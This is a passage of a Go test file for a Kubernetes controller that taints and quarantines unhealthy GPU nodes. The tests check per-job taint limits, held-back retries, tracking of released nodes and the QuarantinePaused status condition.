	if err := c.Get(ctx, types.NamespacedName{Name: "tainted-0"}, &freed); err != nil {
		t.Fatalf("Get(Node) unexpected error: %v", err)
	}
	freed.Spec.Taints = nil
	delete(freed.Labels, accelhealthv1alpha1.LabelUnhealthy)
	if err := c.Update(ctx, &freed); err != nil {
		t.Fatalf("Update(Node) unexpected error: %v", err)
	}

	if res := reconcileNode(t, r, qNode); res != (ctrl.Result{}) {
		t.Errorf("Reconcile() after the slot freed = %+v, want empty", res)
	}
	var node corev1.Node
	if err := c.Get(ctx, types.NamespacedName{Name: qNode}, &node); err != nil {
		t.Fatalf("Get(Node) unexpected error: %v", err)
	}
	if diff := cmp.Diff([]corev1.Taint{qTaint(corev1.TaintEffectNoSchedule)}, node.Spec.Taints); diff != "" {
		t.Errorf("Node taints mismatch (-want +got):\n%s", diff)
	}
	if cond := getQuarantinedCond(t, c); cond == nil || cond.Reason != string(accelhealthv1alpha1.ActionTaintNoSchedule) {
		t.Errorf("Quarantined condition = %+v, want reason %s", cond, accelhealthv1alpha1.ActionTaintNoSchedule)
	}
}

func TestQuarantineOverlappingTaintJobsEachEnforceTheirLimit(t *testing.T) {
	t.Parallel()
	noSched := accelhealthv1alpha1.ActionTaintNoSchedule
	node := qNodeObj(qTargetLabels, nil)
	node.Labels["pool"] = "b"
	objs := []client.Object{
		node,
		qJob("a", accelhealthv1alpha1.DiagnosticJobTypePassive, noSched),
		qPassiveJob("b", noSched, func(j *accelhealthv1alpha1.DiagnosticJob) {
			j.Spec.Target.LabelSelector = &metav1.LabelSelector{MatchLabels: map[string]string{"pool": "b"}}
		}),
		qReport(accelhealthv1alpha1.OutcomeFailed, metav1.ConditionTrue, "RebootOS"),
		// Job a targets 10 Nodes (limit 1) and one is tainted; job b targets 20 Nodes (limit 2) with none tainted.
		qOtherNode("a-tainted", true),
	}
	for i := 0; i < 8; i++ {
		objs = append(objs, qOtherNode(fmt.Sprintf("a-%d", i), false))
	}
	for i := 0; i < 19; i++ {
		n := qOtherNode(fmt.Sprintf("b-%d", i), false, "pool", "b")
		n.Labels["cloud.google.com/gke-accelerator"] = "nvidia-gb200"
		objs = append(objs, n)
	}
	c := newQuarantineClient(t, interceptor.Funcs{}, objs...)
	recorder := record.NewFakeRecorder(10)
	r := &NodeQuarantineReconciler{Client: c, Recorder: recorder, MaxTaintedPercent: 10}

	if res := reconcileNode(t, r, qNode); res.RequeueAfter < quarantineTaintRetryDelay {
		t.Errorf("Reconcile() result = %+v, want a held-back retry", res)
	}
	if cond := getQuarantinedCond(t, c); cond == nil || cond.Reason != accelhealthv1alpha1.ReasonTaintHeldBack {
		t.Errorf("Quarantined condition = %+v, want reason %s because job a is at its limit", cond, accelhealthv1alpha1.ReasonTaintHeldBack)
	}
	if len(recorder.Events) != 1 {
		t.Fatalf("got %d Events, want 1", len(recorder.Events))
	}
	if got, want := <-recorder.Events, "DiagnosticJob a reached its taint limit"; !strings.Contains(got, want) {
		t.Errorf("Event = %q, want it to contain %q", got, want)
	}
}

func TestQuarantineTaintTrackingOnReleaseAndDeletion(t *testing.T) {
	t.Parallel()
	c := newQuarantineClient(t, interceptor.Funcs{},
		qNodeObj(quarantinedLabels(""), nil, qTaint(corev1.TaintEffectNoSchedule)),
		qJob("job", accelhealthv1alpha1.DiagnosticJobTypePassive, accelhealthv1alpha1.ActionTaintNoSchedule),
		qReport(accelhealthv1alpha1.OutcomePassed, metav1.ConditionFalse, sidecar.ReasonNoRecoveryNeeded),
	)
	r := &NodeQuarantineReconciler{Client: c, MaxTaintedPercent: 10, tainted: sets.New(qNode, "deleted-node")}

	reconcileNode(t, r, qNode)
	if r.tainted.Has(qNode) {
		t.Errorf("released Node %s is still tracked as tainted", qNode)
	}
	reconcileNode(t, r, "deleted-node")
	if r.tainted.Len() != 0 {
		t.Errorf("tainted set = %v, want empty after release and deletion", sets.List(r.tainted))
	}
}

func TestSetQuarantinePausedCondition(t *testing.T) {
	t.Parallel()
	report := func(reason string) *accelhealthv1alpha1.DiagnosticReport {
		return qReport(accelhealthv1alpha1.OutcomeFailed, "", "", qQuarantinedCond(metav1.ConditionTrue, reason, "failed"))
	}
	tests := []struct {
		name       string
		action     accelhealthv1alpha1.QuarantineAction
		reports    map[string]*accelhealthv1alpha1.DiagnosticReport
		existing   []metav1.Condition
		wantStatus metav1.ConditionStatus // "" means no condition
		wantReason string
	}{
		{
			name:   "held_back_report_pauses",
			action: accelhealthv1alpha1.ActionTaintNoSchedule,
			reports: map[string]*accelhealthv1alpha1.DiagnosticReport{
				"a": report(string(accelhealthv1alpha1.ActionTaintNoSchedule)), "b": report(accelhealthv1alpha1.ReasonTaintHeldBack),
			},
			wantStatus: metav1.ConditionTrue,
			wantReason: "TaintLimitReached",
		},
		{
			name:       "tainted_reports_do_not_pause",
			action:     accelhealthv1alpha1.ActionTaintPreferNoSchedule,
			reports:    map[string]*accelhealthv1alpha1.DiagnosticReport{"a": report(string(accelhealthv1alpha1.ActionTaintPreferNoSchedule))},
			wantStatus: metav1.ConditionFalse,
			wantReason: "TaintLimitNotReached",
		},
		{
			name:       "no_reports_do_not_pause",
			action:     accelhealthv1alpha1.ActionTaintNoSchedule,
			wantStatus: metav1.ConditionFalse,
			wantReason: "TaintLimitNotReached",
		},
		{
			name:    "label_policy_removes_the_condition",
			action:  accelhealthv1alpha1.ActionLabel,
			reports: map[string]*accelhealthv1alpha1.DiagnosticReport{"b": report(accelhealthv1alpha1.ReasonTaintHeldBack)},
			existing: []metav1.Condition{{
				Type: accelhealthv1alpha1.JobConditionQuarantinePaused, Status: metav1.ConditionTrue, Reason: "TaintLimitReached",
			}},
		},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			djob := qJob("job", accelhealthv1alpha1.DiagnosticJobTypePassive, tc.action)
			djob.Status.Conditions = tc.existing
			setQuarantinePausedCondition(djob, tc.reports)
			cond := meta.FindStatusCondition(djob.Status.Conditions, accelhealthv1alpha1.JobConditionQuarantinePaused)
			switch {
			case tc.wantStatus == "" && cond != nil:
				t.Errorf("QuarantinePaused = %+v, want none", cond)
			case tc.wantStatus != "" && (cond == nil || cond.Status != tc.wantStatus || cond.Reason != tc.wantReason):
				t.Errorf("QuarantinePaused = %+v, want %s/%s", cond, tc.wantStatus, tc.wantReason)
			}
		})
	}
}

// TestDiagnosticJobReconcileMirrorsQuarantinePaused checks that the DiagnosticJob reconciler writes
// QuarantinePaused from the held-back reports of its target Nodes.
func TestDiagnosticJobReconcileMirrorsQuarantinePaused(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	diag := &accelhealthv1alpha1.Diagnostic{
		ObjectMeta: metav1.ObjectMeta{Name: qDiag},
		Spec: accelhealthv1alpha1.DiagnosticSpec{
			AcceleratorFamily: accelhealthv1alpha1.AcceleratorFamilyGPU,
			Template:          &corev1.PodTemplateSpec{Spec: corev1.PodSpec{Containers: []corev1.Container{{Name: "c", Image: "img"}}}},
		},
	}
	djob := qJob("job", accelhealthv1alpha1.DiagnosticJobTypePassive, accelhealthv1alpha1.ActionTaintNoSchedule)
	report := qReport(accelhealthv1alpha1.OutcomeFailed, "", "",
		qQuarantinedCond(metav1.ConditionTrue, accelhealthv1alpha1.ReasonTaintHeldBack, "failed diagnostics: gpu-health"))
	c := newQuarantineClient(t, interceptor.Funcs{}, diag, djob, report, qNodeObj(quarantinedLabels(""), nil))
	r := &DiagnosticJobReconciler{Client: c, Scheme: c.Scheme(), DiagNamespace: "kube-system", PassiveSidecarImage: "test-sidecar:v1"}

	if _, err := r.Reconcile(ctx, ctrl.Request{NamespacedName: types.NamespacedName{Name: djob.Name}}); err != nil {
		t.Fatalf("Reconcile() unexpected error: %v", err)
	}
	var got accelhealthv1alpha1.DiagnosticJob
	if err := c.Get(ctx, types.NamespacedName{Name: djob.Name}, &got); err != nil {
		t.Fatalf("Get(DiagnosticJob) unexpected error: %v", err)
	}
	cond := meta.FindStatusCondition(got.Status.Conditions, accelhealthv1alpha1.JobConditionQuarantinePaused)
	if cond == nil || cond.Status != metav1.ConditionTrue || cond.Reason != "TaintLimitReached" {
		t.Errorf("QuarantinePaused = %+v, want True/TaintLimitReached", cond)
	}
}
